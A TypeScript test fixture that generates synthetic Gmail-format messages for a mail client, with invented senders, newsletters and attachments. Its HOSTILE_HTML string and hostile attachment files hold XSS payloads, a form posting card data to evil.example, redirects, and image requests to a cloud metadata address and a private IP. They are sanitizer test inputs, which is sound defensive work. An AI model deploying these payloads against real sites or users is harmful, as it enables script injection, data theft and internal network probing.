// Ported from pigeon (github.com/hax429/pigeon at 52ae6a6), from pigeon, same owner.
// Synthetic mail in Gmail's JSON shape, converted from the Page prototype
// (Shared/artifacts/pigeon-page/lib/data.js). Every name and address is invented.

export interface GmailHeader { name: string; value: string }
export interface GmailPart {
  partId: string;
  mimeType: string;
  filename: string;
  headers: GmailHeader[];
  /** Gmail gives attachmentId for a file and leaves data out; fake Gmail keeps data beside it and strips it when serving. */
  body: { size: number; data?: string; attachmentId?: string };
  parts?: GmailPart[];
}
export interface GmailMessage {
  id: string;
  threadId: string;
  labelIds: string[];
  snippet: string;
  historyId: string;
  internalDate: string;
  sizeEstimate: number;
  payload: GmailPart;
}

export const FIXTURE_ACCOUNTS = [
  { id: "home", name: "Personal", email: "me@home.example" },
  { id: "work", name: "Work", email: "me@work.example" },
] as const;
export type FixtureAccountId = (typeof FIXTURE_ACCOUNTS)[number]["id"];

type Kind = "people" | "news" | "notif";
export interface Seed {
  id: string;
  kind: Kind;
  account: FixtureAccountId;
  from: string;
  email: string;
  subject: string;
  body: string[];
  unread?: boolean;
  pinned?: boolean;
  count?: number;
  oneClick?: boolean;
  /** Card 24: the text/html part as written ({{IMAGES}} is the fake's image host); else one <p> per paragraph. */
  html?: () => string;
  /** Card 26: files after the text, in a multipart/mixed message. small: in body.data, as Gmail inlines small parts. */
  files?: { name: string; type: string; data: Buffer; cid?: string; small?: boolean }[];
  /** Card 28: the newest message is the owner's (SENT, to this person). */
  mine?: boolean;
  /** Joins the thread of another seed. */
  thread?: string;
  minutesAgo: number;
}

/** Card 26: synthetic file bytes. fakePng is HTML declared as image/png. */
export const FILES = {
  pdf: Buffer.from("%PDF-1.4\n% synthetic btd fixture\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF\n"),
  png: Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64"),
  zip: Buffer.from("504b0506" + "00".repeat(18), "hex"),
  html: Buffer.from("<html><body><script>parent.alert(1)</script><p>hostile</p></body></html>"),
  svg: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><circle r="4"/></svg>'),
  fakePng: Buffer.from("<html><script>alert(document.domain)</script></html>"),
};

export const SEEDS: Seed[] = [
  { id: "m1", kind: "people", account: "work", pinned: true, unread: true, count: 3, from: "Maya Okafor", email: "maya@okafor.example", minutesAgo: 30,
    subject: "Grant summary draft, can you look by Friday?",
    body: ["Hi! The summary is down to two pages now. The budget table moved to the appendix, and section 3 reads much better.", "Could you check the methods paragraph and tell me if the timeline feels realistic? The portal closes Friday at 17:00.", "Thanks, Maya"] },
  { id: "m2", kind: "people", account: "home", pinned: true, unread: true, from: "Leah Cohen", email: "leah@cohen.example", minutesAgo: 55,
    subject: "Photos from the weekend",
    body: ["Uploaded 40 photos to the shared album. The one of the lake at sunrise is my favorite.", "Dinner at ours next Sunday? Bring the good bread."] },
  { id: "m3", kind: "people", account: "home", unread: true, count: 2, from: "Theo Lindqvist", email: "theo@lindqvist.example", minutesAgo: 97,
    subject: "Saturday climbing? 10:00 at the north wall",
    body: ["Booked the north wall for Saturday 10:00. Two ropes, so we can bring one more person.", "In or out? I need to confirm by Thursday night."] },
  { id: "m4", kind: "people", account: "work", count: 4, from: "Priya Raman", email: "priya@raman.example", minutesAgo: 1500,
    subject: "Notes from today’s review and two open questions",
    body: ["Notes are below. Two things are still open:", "1. Do we keep the weekly export or move to on demand?", "2. Who owns the onboarding copy after the handoff?", "No rush, but an answer before Tuesday would help."] },
  { id: "m5", kind: "people", account: "home", from: "Ana Ruiz", email: "ana.ruiz@building.example", minutesAgo: 1600,
    subject: "Water shut off on Tuesday, 9:00 to 12:00",
    body: ["Hello everyone, the plumbers replace the main valve on Tuesday. Water will be off from 9:00 to 12:00.", "Please keep the basement door unlocked that morning. Thank you, Ana"] },
  { id: "m6", kind: "people", account: "work", from: "Sam Ortiz", email: "sam@ortiz.example", minutesAgo: 4000,
    subject: "Intro: you and Kai should talk",
    body: ["Kai runs the data team at a small studio and is fighting the same sync problems you described.", "I think 30 minutes would save you both a week."] },
  { id: "g1", kind: "people", account: "work", unread: true, from: "Hana Mori", email: "hana@uni.example", minutesAgo: 20,
    subject: "Question about your talk on local first apps",
    body: ["I saw your talk and have a question about conflict resolution for offline edits. Do you have ten minutes next week?"] },
  { id: "g2", kind: "people", account: "work", unread: true, from: "Ravi at Cloudnest", email: "ravi@cloudnest.example", minutesAgo: 52,
    subject: "Quick question about your stack",
    body: ["Teams like yours cut hosting costs by 40 percent. Worth a 15 minute call?"] },
  { id: "n1", kind: "news", account: "home", unread: true, oneClick: true, from: "The Slow Web", email: "issues@slowweb.example", minutesAgo: 130,
    subject: "Issue 88: Quiet interfaces", body: ["This week: why calm software wins on the tenth use, not the first."] },
  { id: "n2", kind: "news", account: "home", unread: true, from: "Field Notes Weekly", email: "hello@fieldnotes.example", minutesAgo: 218,
    subject: "Five maps of rivers you have never seen", body: ["Rivers drawn by hand, by satellite and by sound."] },
  { id: "n3", kind: "news", account: "home", from: "Bread and Method", email: "bake@breadmethod.example", minutesAgo: 1700,
    subject: "Rye season starts now", body: ["A 70 percent rye that forgives a cold kitchen."] },
  { id: "u1", kind: "notif", account: "home", unread: true, from: "Ledger Bank", email: "no-reply@ledger.example", minutesAgo: 159,
    subject: "Your November statement is ready", body: ["Your statement for November is ready in online banking."] },
  { id: "u2", kind: "notif", account: "home", unread: true, from: "Parcelpost", email: "no-reply@parcelpost.example", minutesAgo: 176,
    subject: "Your package is out for delivery", body: ["Arriving today between 13:00 and 15:00."] },
  { id: "u3", kind: "notif", account: "work", unread: true, from: "Repo Bot", email: "no-reply@repo.example", minutesAgo: 210,
    subject: "3 checks passed on pull request #18", body: ["All checks passed. Ready to merge."] },
  { id: "u4", kind: "notif", account: "home", from: "TrainCo", email: "no-reply@trainco.example", minutesAgo: 1800,
    subject: "Your ticket: Berlin to Prague, Dec 12, 08:46", body: ["Coach 7, seat 64. Show the QR code on your phone."] },
  { id: "u5", kind: "notif", account: "work", from: "Repo Bot", email: "no-reply@repo.example", minutesAgo: 4100,
    subject: "Pull request #17 was merged", body: ["Merged into main."] },
  { id: "h1", kind: "news", account: "home", unread: true, from: "Northwind Outfitters", email: "deals@northwind.example", minutesAgo: 240,
    subject: "Code WARM: 30% off winter layers", body: ["Winter layers, 30% off with code WARM.", "Shop now: https://northwind.example/sale"], html: () => NEWSLETTER_HTML },
  { id: "h2", kind: "news", account: "home", from: "Prize Desk", email: "win@prizedesk.example", minutesAgo: 260,
    subject: "You have won (hostile HTML test mail)", body: ["Claim your prize."], html: () => HOSTILE_HTML },
  { id: "h3", kind: "news", account: "home", from: "Nightjar Notes", email: "notes@nightjar.example", minutesAgo: 270,
    subject: "Night mode issue: stars over the bay", body: ["This mail has its own dark look."], html: () => DARK_HTML },
];

/** Card 26: mails with files, in fake Gmail only with startFakeGmail({ files: true }) (the card 26 tests and the local demo). */
export const FILE_SEEDS: Seed[] = [
  { id: "a1", kind: "people", account: "home", unread: true, from: "Ines Duarte", email: "ines@duarte.example", minutesAgo: 280,
    subject: "Signed contract and photos", body: ["Here are the signed contract, a photo of the lake and the notes."],
    files: [{ name: "Facture été.pdf", type: "application/pdf", data: FILES.pdf }, { name: "lake.png", type: "image/png", data: FILES.png }, { name: "notes.zip", type: "application/zip", data: FILES.zip, small: true }] },
  { id: "a2", kind: "people", account: "home", from: "Mira Sato", email: "mira@sato.example", minutesAgo: 290, subject: "Our new logo", body: ["Our new logo is in this mail."],
    html: () => '<p>Our new logo:</p><img src="cid:logo@sato.example" width="64" height="64" alt="Sato logo">',
    files: [{ name: "logo.png", type: "image/png", data: FILES.png, cid: "logo@sato.example" }] },
  { id: "a3", kind: "people", account: "home", from: "Files Desk", email: "files@hostile.example", minutesAgo: 300, subject: "Hostile attachments (test mail)", body: ["Three files that must never run."],
    files: [{ name: "hostile.html", type: "text/html", data: FILES.html }, { name: "evil.svg", type: "image/svg+xml", data: FILES.svg }, { name: "photo.png", type: "image/png", data: FILES.fakePng }] },
];

/** Card 28: triage mails, in fake Gmail only with startFakeGmail({ triage: true }). Days are before NOW. */
const DAY = 24 * 60;
export const TRIAGE_SEEDS: Seed[] = [
  { id: "n1", kind: "people", account: "home", unread: true, from: "Nora Field", email: "nora@field.example", minutesAgo: 15, subject: "Hello from a first time sender", body: ["We have not met yet."] },
  { id: "b0", kind: "people", account: "home", from: "Prize Offers", email: "offers@spammy.example", minutesAgo: 25, subject: "Act now", body: ["Limited offer."] },
  { id: "s4", kind: "people", account: "home", mine: true, from: "Omar Reyes", email: "omar@reyes.example", minutesAgo: 4 * DAY, subject: "Quote for the roof", body: ["Could you send the quote?"] },
  { id: "s2", kind: "people", account: "home", mine: true, from: "Pia Lund", email: "pia@lund.example", minutesAgo: 2 * DAY, subject: "Lunch on Friday", body: ["Are you free on Friday?"] },
  { id: "s8", kind: "people", account: "home", count: 2, from: "Quinn Hale", email: "quinn@hale.example", minutesAgo: 8 * DAY - 120, subject: "Lease renewal", body: ["Yes, renewed. Thanks!"] },
  { id: "d1", kind: "people", account: "home", from: "Visa Office", email: "desk@visa.example", minutesAgo: 35, subject: "Visa form due", body: ["Please send the form."] },
  ...[1, 2, 3, 4].map((n): Seed => ({ id: `g${n}`, kind: "people", account: "home", from: "Rowan Busy", email: "rowan@busy.example", minutesAgo: 40 + n, subject: `Busy thread ${n}`, body: [`Note ${n}.`] })),
];
/** Card 28: the blocked sender's next two threads, added on a later fake sync. */
export const BLOCK_LATER: Seed[] = [1, 2].map((n) => ({ id: `b${n}`, kind: "people", account: "home", from: "Prize Offers", email: "offers@spammy.example", minutesAgo: 1, subject: `Act now ${n}`, body: ["Another offer."] }));

/** Card 24 F: a dark aware mail, with a color-scheme meta and its own dark rule. Synthetic. */
export const DARK_HTML = `<html><head><meta name="color-scheme" content="light dark"><meta name="supported-color-schemes" content="light dark">
<style>body{background:#ffffff;color:#111111}@media (prefers-color-scheme: dark){body{background:#000000;color:#f5f5f5}a{color:#8ab4f8}}</style></head>
<body><h1>Stars over the bay</h1><p>This mail has its own dark look.</p><a href="https://nightjar.example/issue">Read online</a></body></html>`;

/** Card 24: a 600 px table newsletter with 3 remote images, a 1x1 tracker, a style element and a link. Synthetic. */
export const NEWSLETTER_HTML = `<!doctype html><html><head><meta charset="utf-8"><title>Northwind</title>
<style>.wrap{width:600px;margin:0 auto;font-family:Arial,sans-serif}.hero{background:url("{{IMAGES}}/images/hero.png") #1d3557;color:#fff}a.cta{background:#e63946;color:#fff;padding:12px 24px}</style></head>
<body style="margin:0;background:#f1faee"><table class="wrap" width="600" cellpadding="0" cellspacing="0" border="0" align="center">
<tr><td class="hero" style="padding:24px"><img src="{{IMAGES}}/images/logo.png" width="120" height="40" alt="Northwind"></td></tr>
<tr><td><img src="{{IMAGES}}/images/banner.png" width="600" height="240" alt="Winter layers, 30% off"></td></tr>
<tr><td style="padding:24px;font-size:18px">Winter layers, 30% off with code <b>WARM</b>.</td></tr>
<tr><td style="padding:0 24px 24px"><a class="cta" href="https://northwind.example/sale">Shop now</a></td></tr>
<tr><td><img src="{{IMAGES}}/images/footer.png" width="600" height="80" alt=""></td></tr>
</table><img src="{{IMAGES}}/images/open.gif?r=home" width="1" height="1" alt=""></body></html>`;

/** Card 24: everything the sanitizer must remove or neuter. Synthetic. */
export const HOSTILE_HTML = `<html><head><meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/">
<link rel="stylesheet" href="https://evil.example/x.css"><style>@import url("https://evil.example/i.css");.x{background:url(javascript:alert(1))}.y{width:expression(alert(1))}.z{position:fixed;top:0}</style></head>
<body><script>alert(1)</script><p onclick="alert(1)">Claim your prize.</p>
<img src="x" onerror="alert(1)"><a href="javascript:alert(1)">claim</a><a href="&#106;avascript&colon;alert(1)">claim 2</a>
<iframe src="https://evil.example/frame"></iframe><form action="https://evil.example/steal"><input name="card"><button formaction="https://evil.example/b">Send</button><span>form text</span></form>
<svg><script>alert(1)</script><circle r="4"/></svg><div style="background:url(javascript:alert(1))">styled</div>
<img src="http://169.254.169.254/latest/meta-data/" alt="metadata"><img src="http://10.0.0.7/admin.png" alt="private"><img src="cid:logo@prize" alt="inline" width="40" height="20">
<object data="https://evil.example/o"></object><embed src="https://evil.example/e"><noscript><p>no script text</p></noscript></body></html>`;

/** Held back from the mailbox; the incremental sync test adds it. */
export const HELD_BACK: Seed = {
  id: "m7", thread: "m3", kind: "people", account: "home", unread: true, from: "Theo Lindqvist", email: "theo@lindqvist.example", minutesAgo: 1,
  subject: "Ropes are booked", body: ["Got a third rope, so bring anyone you like."],
};

const NOW = Date.parse("2026-12-05T10:00:00.000Z");
const b64 = (s: string) => Buffer.from(s, "utf8").toString("base64url");
const esc = (s: string) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

function textPart(partId: string, mimeType: string, text: string): GmailPart {
  return { partId, mimeType, filename: "", headers: [{ name: "Content-Type", value: `${mimeType}; charset="UTF-8"` }], body: { size: Buffer.byteLength(text), data: b64(text) } };
}

/** Builds the Gmail messages for one seed: `count` messages, the last one from the sender. */
export function seedToMessages(seed: Seed, historyId: number, images = "http://127.0.0.1"): GmailMessage[] {
  const me = FIXTURE_ACCOUNTS.find((a) => a.id === seed.account)!;
  const sender = `${seed.from} <${seed.email}>`;
  const count = seed.count ?? 1;
  const out: GmailMessage[] = [];
  for (let i = 0; i < count; i++) {
    const last = i === count - 1;
    const fromSender = ((count - 1 - i) % 2 === 0) !== !!seed.mine;
    const paragraphs = last ? seed.body : [`Earlier note ${i + 1} in this thread.`];
    const text = paragraphs.join("\n\n");
    const html = last && seed.html ? seed.html().replaceAll("{{IMAGES}}", images) : paragraphs.map((p) => `<p>${esc(p)}</p>`).join("");
    const at = NOW - (seed.minutesAgo + (count - 1 - i) * 90) * 60_000;
    const headers: GmailHeader[] = [
      { name: "From", value: fromSender ? sender : `${me.name} <${me.email}>` },
      { name: "To", value: fromSender ? `${me.name} <${me.email}>` : sender },
      { name: "Subject", value: i === 0 ? seed.subject : `Re: ${seed.subject}` },
      { name: "Date", value: new Date(at).toUTCString() },
      { name: "Message-ID", value: `<${seed.id}.${i}@fixtures.example>` },
    ];
    if (seed.kind === "news") {
      headers.push({ name: "List-Id", value: `<${seed.email.split("@")[1]}>` });
      headers.push({ name: "List-Unsubscribe", value: `<mailto:leave@${seed.email.split("@")[1]}>, <https://${seed.email.split("@")[1]}/leave>` });
      if (seed.oneClick) headers.push({ name: "List-Unsubscribe-Post", value: "List-Unsubscribe=One-Click" });
    }
    const category = { people: "CATEGORY_PERSONAL", news: "CATEGORY_PROMOTIONS", notif: "CATEGORY_UPDATES" }[seed.kind];
    const labelIds = fromSender ? ["INBOX", category] : ["SENT"];
    if (fromSender && last && seed.unread) labelIds.push("UNREAD");
    if (fromSender && seed.pinned) labelIds.push("STARRED");
    const id = count === 1 ? seed.id : `${seed.id}-${i + 1}`;
    const alternative: GmailPart = { partId: "", mimeType: "multipart/alternative", filename: "", headers, body: { size: 0 }, parts: [textPart("0", "text/plain", text), textPart("1", "text/html", html)] };
    const files = last ? seed.files ?? [] : [];
    const payload: GmailPart = !files.length ? alternative : { partId: "", mimeType: "multipart/mixed", filename: "", headers, body: { size: 0 }, parts: [
      { ...alternative, partId: "0", headers: [], parts: alternative.parts!.map((p) => ({ ...p, partId: `0.${p.partId}` })) },
      ...files.map((f, n): GmailPart => ({ partId: String(n + 1), mimeType: f.type, filename: f.name,
        headers: [{ name: "Content-Type", value: `${f.type}; name="${f.name}"` }, { name: "Content-Disposition", value: `${f.cid ? "inline" : "attachment"}; filename="${f.name}"` },
          ...(f.cid ? [{ name: "Content-ID", value: `<${f.cid}>` }] : [])],
        body: { size: f.data.length, data: f.data.toString("base64url"), ...(f.small ? {} : { attachmentId: `att-${id}-${n + 1}` }) } }))] };
    out.push({
      id,
      threadId: `t-${seed.thread ?? seed.id}`,
      labelIds,
      snippet: text.slice(0, 100),
      historyId: String(historyId),
      internalDate: String(at),
      sizeEstimate: text.length + html.length,
      payload,
    });
  }
  return out;
}
